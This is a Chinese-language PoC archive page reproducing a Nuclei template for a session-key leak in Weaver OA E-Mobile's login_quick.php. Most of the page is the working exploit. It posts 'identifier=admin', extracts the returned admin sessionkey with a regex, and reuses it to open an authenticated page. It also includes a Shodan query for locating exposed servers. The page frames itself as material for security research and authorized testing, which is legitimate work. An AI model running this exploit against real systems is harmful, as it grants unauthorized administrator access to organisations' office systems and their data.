---
title: 'weaver-login-sessionkey: OA E-Mobile login_quick.php - Login SessionKey'
cve: ''
severity: 高危
type: ''
vendor: 泛微
product: weaver login sessionkey
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/weaver/weaver-login-sessionkey.yaml
biupoc_url: https://poc.biu.life/ti/l_rPYC6BUdBtCGpB64sNNZYsuHLLO72N8w-Z7VmgOYgcbO4eisLu8JrRyLIPbqunBoZ07owV1A_0BH1TactASnhTHW_ZvfDcgbHDgYnbf4xqmHa5Vw
references:
- https://www.scribd.com/document/750003702/nykaa
- https://github.com/projectdiscovery/nuclei-templates
- https://emobile.weaver.com.cn/
- https://rivers.chaitin.cn/blog/cqli76h0lnec5jjug6hg
- https://www.cnblogs.com/AtesetEnginner/p/13185614.html
- https://mobile.weaver.com.cn/portal/
---

# weaver-login-sessionkey: OA E-Mobile login_quick.php - Login SessionKey

> 数据来源：[BiuPoC](https://poc.biu.life/ti/l_rPYC6BUdBtCGpB64sNNZYsuHLLO72N8w-Z7VmgOYgcbO4eisLu8JrRyLIPbqunBoZ07owV1A_0BH1TactASnhTHW_ZvfDcgbHDgYnbf4xqmHa5Vw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：weaver login sessionkey
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

login_quick.php in OA E-Mobile leaks session key.

## PoC

```yaml
id: weaver-login-sessionkey

info:
  name: OA E-Mobile login_quick.php - Login SessionKey
  author: SleepingBag945
  severity: high
  description: login_quick.php in OA E-Mobile leaks session key.
  metadata:
    max-request: 2
    shodan-query: http.html:"E-Mobile"
  tags: weaver,e-mobile,oa,vuln

http:
  - raw:
      - |
        POST /E-mobile/App/System/Login/login_quick.php HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        identifier=admin
      - |
        GET /E-mobile/App/Init.php?m=all_Create&detailid=&fromid=&sessionkey={{timestamp}} HTTP/1.1
        Host: {{Hostname}}

    extractors:
      - type: regex
        name: timestamp
        internal: true
        group: 1
        regex:
          - '\"sessionkey\":\"(.*?)\"'

    matchers-condition: and
    matchers:
      - type: dsl
        dsl:
          - "status_code_1 == 200 && contains(body_1,'{{timestamp}}')"
          - "status_code_2 == 200 && contains(body_2,'<title>新建')"
        condition: and
# digest: 490a00463044022071231ee9505bee1352b7f7562214f50ac0a20228cf9fcfcb771f35d5c033885a02200a2732f9c662bc3d7e36588e63d5ce42b8de82d1532468352b79517ed6d218ba:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_weaver-login-sessionkey-oa-e-mobile-login-quick-php-login-sessionkey.yaml`](../../pocs/2025/2025_weaver-login-sessionkey-oa-e-mobile-login-quick-php-login-sessionkey.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/weaver/weaver-login-sessionkey.yaml
- https://www.scribd.com/document/750003702/nykaa
- https://github.com/projectdiscovery/nuclei-templates
- https://emobile.weaver.com.cn/
- https://rivers.chaitin.cn/blog/cqli76h0lnec5jjug6hg
- https://www.cnblogs.com/AtesetEnginner/p/13185614.html
- https://mobile.weaver.com.cn/portal/
